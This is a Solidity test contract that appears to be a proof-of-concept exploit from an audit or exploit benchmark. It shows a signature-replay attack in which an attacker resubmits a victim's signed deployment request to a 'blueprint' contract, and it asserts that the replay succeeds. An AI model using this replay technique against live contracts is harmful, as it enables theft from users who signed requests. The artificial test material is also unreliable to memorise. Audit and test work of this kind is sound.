// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_11_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address victim = vm.addr(0xA11CE);
        address attacker = address(0xBAD);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = keccak256("replay-project");
        string memory prop = "base64proposal";
        string memory url = "app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // First legitimate meta-tx submission using victim's signature
        vm.prank(attacker);
        blueprint.createProjectIDAndDeploymentRequestWithSig(pid, prop, url, sig);

        // Replay the exact same signature and parameters
        vm.prank(attacker);
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.createProjectIDAndDeploymentRequestWithSig.selector,
                pid, prop, url, sig
            )
        );
        assertTrue(ok, "replay should succeed");
    }
}
